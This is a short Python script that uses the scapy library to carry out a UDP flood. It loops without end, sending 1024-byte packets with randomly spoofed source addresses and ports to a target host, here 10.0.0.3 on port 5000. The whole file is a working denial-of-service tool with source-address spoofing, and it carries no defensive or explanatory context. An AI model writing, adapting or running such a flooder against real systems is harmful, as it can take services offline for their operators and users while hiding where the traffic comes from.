from scapy.all import *
import random

def udp_flood(target_ip, target_port):
    while True:
        ip = IP(src="10.0.0.%d" % random.randint(10, 250), dst=target_ip)
        udp = UDP(sport=random.randint(1024,65535), dport=target_port)
        pkt = ip/udp/Raw(load="X"*1024)
        send(pkt, verbose=False)

if __name__ == "__main__":
    udp_flood("10.0.0.3", 5000)
